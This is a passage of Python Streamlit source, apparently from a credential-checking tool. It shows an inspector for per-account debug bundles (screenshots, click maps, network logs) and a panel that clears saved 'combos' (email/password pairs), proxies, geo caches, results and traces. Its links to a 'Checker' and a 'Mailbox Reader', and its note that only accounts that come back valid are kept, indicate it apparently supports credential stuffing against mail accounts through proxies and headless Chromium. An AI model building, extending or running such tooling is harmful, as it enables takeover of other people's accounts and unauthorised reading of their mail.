                    pass
                st.session_state[_INSPECT_KEY] = _out
                _ledger("ms-web inspect", "%s -> %s"
                        % (_dbg_email, _out.get("status")))
                if _out.get("error"):
                    st.error(_out["error"])
                else:
                    st.success("Done: **%s** - %s. %d shot(s) kept of %d taken."
                               % (_out.get("status"), _out.get("detail"),
                                  _out.get("shots") or 0,
                                  _out.get("captured") or 0))

    st.markdown("#### Bundles")
    _bundles = []
    _seen_dirs = set()

    def _add_bundle(email, path, status):
        if not path:
            return
        try:
            key = os.path.abspath(str(path))
        except Exception:
            key = str(path)
        if key in _seen_dirs:
            return
        _seen_dirs.add(key)
        _bundles.append((email, path, status))

    # 1) Rows that survived a COMPLETED run (run_batch returns them with the
    #    inspect path on each row).
    for _r in (st.session_state.get(_RESULTS_KEY) or []):
        if _r.get("inspect"):
            _add_bundle(_r.get("email"), _r.get("inspect"), _r.get("status"))

    # 2) The single-account run from this section.
    _single = st.session_state.get(_INSPECT_KEY)
    if _single and _single.get("dir"):
        _add_bundle(_single.get("email"), _single.get("dir"),
                    _single.get("status"))

    # 3) A STOPPED run never writes the inspect path to the record, so a stop
    #    or a reload loses the row's "inspect" field and this section read
    #    "No bundle yet" while the folders were on disk. Discover them by
    #    scanning the debug root, using summary.json for the email and status.
    try:
        _root = _debug_root()
        if os.path.isdir(_root):
            for _name in sorted(os.listdir(_root)):
                _path = os.path.join(_root, _name)
                if not os.path.isdir(_path):
                    continue
                _b_email = _name
                _b_status = ""
                try:
                    with open(os.path.join(_path, "summary.json"),
                              encoding="utf-8") as _fh:
                        _summ = json.load(_fh)
                    if isinstance(_summ, dict):
                        _b_email = _summ.get("email") or _b_email
                        _b_status = _summ.get("status") or _b_status
                except Exception:
                    pass
                _add_bundle(_b_email, _path, _b_status)
    except Exception:
        pass

    if not _bundles:
        st.caption("No bundle yet. Run a batch with this on, or use the single "
                   "run above.")
    for _b_email, _b_dir, _b_status in _bundles[:40]:
        _zip_bytes, _zip_note = ms_web.zip_bundle(_b_dir)
        with st.expander("%s - %s" % (_b_email, _b_status),
                         expanded=(_b_email == (_single or {}).get("email"))):
            st.caption("`%s`" % _b_dir)
            if _zip_bytes:
                st.download_button(
                    "\u2b07 Download this bundle (zip)", data=_zip_bytes,
                    file_name="inspect_%s.zip" % ms_web._slug(_b_email),
                    mime="application/zip", key="zip_%s" % ms_web._slug(_b_email),
                    width="stretch")
            else:
                st.caption("Could not zip: %s" % _zip_note)

            _all = sorted(os.listdir(_b_dir)) if os.path.isdir(_b_dir) else []
            _maps = [n for n in _all if n.startswith("clickmap_")]

            def _read(_name, _cap=120000):
                try:
                    with open(os.path.join(_b_dir, _name), encoding="utf-8",
                              errors="ignore") as _fh:
                        return _fh.read(_cap)
                except Exception:
                    return ""

            try:
                _summ = json.loads(_read("summary.json") or "{}")
            except Exception:
                _summ = {}
            _caps = _summ.get("capture") or []

            if _maps:
                # The last checkpoint on a marketing-page timeout holds one
                # control, so the map is pickable instead of last-only.
                _pick = st.selectbox(
                    "Click map at which checkpoint", _maps,
                    index=len(_maps) - 1,
                    key="cm_%s_%s" % (ms_web._slug(_b_email), _b_email))
                try:
                    _map_rows = json.loads(_read(_pick, 400000) or "[]")
                except Exception:
                    _map_rows = []
                st.markdown("**Click map** - `%s`, %d control(s)."
                            % (_pick, len(_map_rows)))
                if _map_rows:
                    st.dataframe(_map_rows, width="stretch", height=220,
                                 hide_index=True)

            for _sn in [n for n in _all if n.startswith("shot_")]:
                try:
                    with open(os.path.join(_b_dir, _sn), "rb") as _fh:
                        st.image(_fh.read(), caption=_sn)
                except Exception:
                    continue

            _cc1, _cc2 = st.columns(2)
            with _cc1:
                st.markdown("**Console**")
                if "console" not in _caps:
                    st.caption("not requested for this run")
                else:
                    st.code(_read("console.jsonl") or "empty", language="text")
            with _cc2:
                st.markdown("**Notes**")
                st.code(_read("notes.log") or "empty", language="text")
            with st.expander("Network"):
                if "network" not in _caps:
                    st.caption("not requested for this run")
                else:
                    st.code(_read("network.jsonl") or "empty", language="text")
            with st.expander("Sources and resources"):
                st.code(_read("sources.json") or "not requested", language="json")
                st.code(_read("resources.json") or "not requested", language="json")
            with st.expander("DOM snapshots"):
                for _hn in [n for n in _all if n.startswith("elements_")]:
                    st.download_button(_hn, data=_read(_hn).encode("utf-8"),
                                       file_name=_hn, mime="text/html",
                                       key="dom_%s_%s" % (ms_web._slug(_b_email),
                                                          _hn),
                                       width="stretch")
# @@END 018 INSPECTOR

# @@BLOCK 019 FOOTER deps=018
import shutil

_save_state()

st.markdown("---")
st.markdown("### 11. Saved state")
st.caption("Kept under your own prefix; survives a reload AND a page change. "
           "Clear only what you mean to.")

_FLASH_KEY = "_mw_flash"
_GROUP_LABELS = {
    "combos": "Combos", "proxies": "Proxies", "settings": "Settings",
    "inspector": "Inspector", "bundles": "Bundles", "results": "Results",
    "trace": "Trace", "all": "EVERYTHING",
}

_flash = st.session_state.pop(_FLASH_KEY, None)
if _flash:
    st.success("✅ Successfully deleted: %s" % _flash)


def _fmt_list(items, max_show=4):
    items = [str(x) for x in (items or []) if x]
    if not items:
        return "none"
    if len(items) <= max_show:
        return ", ".join(items)
    return ", ".join(items[:max_show]) + " (+%d more)" % (len(items) - max_show)


def _delete_bundles():
    """Delete every inspector bundle under the debug root.

    Returns (removed_names, failed_names). Uses os.listdir instead of
    ms_web.list_bundles because that helper caps at 60 folders; a wipe must
    remove every bundle, not just the newest 60.
    """
    root = _debug_root()
    removed, failed = [], []
    if not root or not os.path.isdir(root):
        return removed, failed
    try:
        names = sorted(os.listdir(root))
    except Exception:
        return removed, failed
    for name in names:
        path = os.path.join(root, name)
        try:
            if os.path.isdir(path):
                shutil.rmtree(path)
                if not os.path.exists(path):
                    removed.append(name)
                else:
                    failed.append(name)
            elif os.path.isfile(path):
                os.remove(path)
                removed.append(name)
        except Exception:
            try:
                if os.path.isdir(path):
                    shutil.rmtree(path, ignore_errors=True)
                if not os.path.exists(path):
                    removed.append(name)
                else:
                    failed.append(name)
            except Exception:
                failed.append(name)
    return removed, failed


def _clear(which):
    """Clear one saved group, or everything. Returns a summary of what went.

    Overrides the version in block 006 for the section 11 buttons so every
    action reports its counts and names, and so `bundles` is a first-class
    group that deletes the debug folders on disk as well as the rows that point
    at them.
    """
    parts = []

    if which == "all":
        removed_b, failed_b = _delete_bundles()
        n_res = len(st.session_state.get(_RESULTS_KEY) or [])
        n_tr = len(st.session_state.get(_TRACE_KEY) or [])
        n_combos = len(_parse(_sv("paste", "") or ""))
        for k in _SV:
            st.session_state.pop("_sv_" + k, None)
        st.session_state.pop(_RESULTS_KEY, None)
        st.session_state.pop(_TRACE_KEY, None)
        st.session_state.pop(_HEALTH_KEY, None)
        st.session_state.pop(_INSPECT_KEY, None)
        parts.append("combos (%d), proxies, geo, settings, inspector, "
                     "results (%d), trace (%d)" % (n_combos, n_res, n_tr))
        if removed_b:
            parts.append("%d bundle folder(s): %s"
                         % (len(removed_b), _fmt_list(removed_b)))
        elif failed_b:
            parts.append("bundles failed: %s" % _fmt_list(failed_b))
        else:
            parts.append("bundles (none on disk)")
    elif which == "bundles":
        removed_b, failed_b = _delete_bundles()
        st.session_state.pop(_INSPECT_KEY, None)
        _res = st.session_state.get(_RESULTS_KEY)
        if isinstance(_res, list):
            for _r in _res:
                if isinstance(_r, dict) and _r.get("inspect"):
                    _r["inspect"] = ""
        if removed_b:
            parts.append("%d bundle folder(s): %s"
                         % (len(removed_b), _fmt_list(removed_b)))
        else:
            parts.append("no bundle folder(s) on disk")
        if failed_b:
            parts.append("could not remove: %s" % _fmt_list(failed_b))
    else:
        if which == "combos":
            _acc = _parse(_sv("paste", "") or "")
            _emails = [a[0] for a in _acc]
            parts.append("%d combo(s)%s"
                         % (len(_acc),
                            (": " + _fmt_list(_emails)) if _emails else ""))
        elif which == "proxies":
            _plines = [l for l in (_sv("proxies", "") or "").splitlines() if l.strip()]
            _n_geo = len(_sv("geo") or {})
            parts.append("pasted proxy lines (%d), cached countries (%d)"
                         % (len(_plines), _n_geo))
        elif which == "settings":
            parts.append("run settings (%s)"
                         % ", ".join(_SV_CLEAR.get("settings", ())))
        elif which == "inspector":
            parts.append("inspector settings (%s)"
                         % ", ".join(_SV_CLEAR.get("inspector", ())))
        elif which == "results":
            n_res = len(st.session_state.get(_RESULTS_KEY) or [])
            parts.append("%d result row(s), run record, partial file" % n_res)
        elif which == "trace":
            n_tr = len(st.session_state.get(_TRACE_KEY) or [])
            parts.append("%d trace line(s)" % n_tr)

        for k in _SV_CLEAR.get(which, ()):
            st.session_state.pop("_sv_" + k, None)
        if which == "proxies":
            st.session_state.pop(_HEALTH_KEY, None)
        if which == "results":
            st.session_state.pop(_RESULTS_KEY, None)
        if which == "trace":
            st.session_state.pop(_TRACE_KEY, None)
        if which == "inspector":
            st.session_state.pop(_INSPECT_KEY, None)

    if which in ("all", "proxies"):
        st.session_state[_GEO_LOADED_KEY] = False
        ms_web.save_geo(_geo_path(), {})
    if which in ("all", "combos", "results"):
        _run_clear()
        _partial_clear()
    st.session_state.pop(_PENDING_KEY, None)
    _save_state()
    return "; ".join(parts) if parts else which


_confirm = st.toggle("Confirm before clearing", key="_mw_confirm_clear",
                     value=bool(_sv("confirm_clear", True)),
                     help="Ask twice. Off means a single click wipes the group.")
_sv_set("confirm_clear", _confirm)

_pending = st.session_state.get(_PENDING_KEY)


def _clear_btn(label, group, width="stretch", kind="secondary"):
    if _confirm and _pending == group:
        if st.button("Confirm %s" % label, key="cf_%s" % group, width=width,
                     type="primary"):
            st.session_state[_FLASH_KEY] = _clear(group)
            st.rerun()
    else:
        if st.button(label, key="cl_%s" % group, width=width, type=kind):
            if _confirm:
                st.session_state[_PENDING_KEY] = group
                st.rerun()
            st.session_state[_FLASH_KEY] = _clear(group)
            st.rerun()


_c1, _c2, _c3, _c4, _c5, _c6, _c7, _c8 = st.columns(8)
with _c1:
    _clear_btn("Combos", "combos")
with _c2:
    _clear_btn("Proxies", "proxies")
with _c3:
    _clear_btn("Settings", "settings")
with _c4:
    _clear_btn("Inspector", "inspector")
with _c5:
    _clear_btn("Bundles", "bundles")
with _c6:
    _clear_btn("Results", "results")
with _c7:
    _clear_btn("Trace", "trace")
with _c8:
    _clear_btn("EVERYTHING", "all", kind="primary")

if _pending:
    _plabel = _GROUP_LABELS.get(_pending, _pending)
    st.warning(
        "⏳ **Pending delete: %s** — click **Confirm %s** a second time to delete, "
        "or press another group to switch." % (_plabel, _plabel)
    )

st.markdown("---")
_f1, _f2, _f3 = st.columns(3)
with _f1:
    try:
        st.page_link("app.py", label="\u26a1 Checker", width="stretch")
    except Exception:
        st.caption("Checker lives at app.py")
with _f2:
    try:
        st.page_link("pages/3_Mailbox_Reader.py", label="\U0001f4ec Mailbox Reader",
                     width="stretch")
    except Exception:
        st.caption("Reader lives at pages/3_Mailbox_Reader.py")
with _f3:
    try:
        st.page_link("pages/11_Admin.py", label="\U0001f6e0 Page Control",
                     width="stretch")
    except Exception:
        st.caption("Page Control lives at pages/11_Admin.py")

st.caption("Headless Chromium via Playwright. Nothing is written for an account "
           "that does not come back valid, and nothing leaves your own prefix.")
# @@END 019 FOOTER
# @@EOF
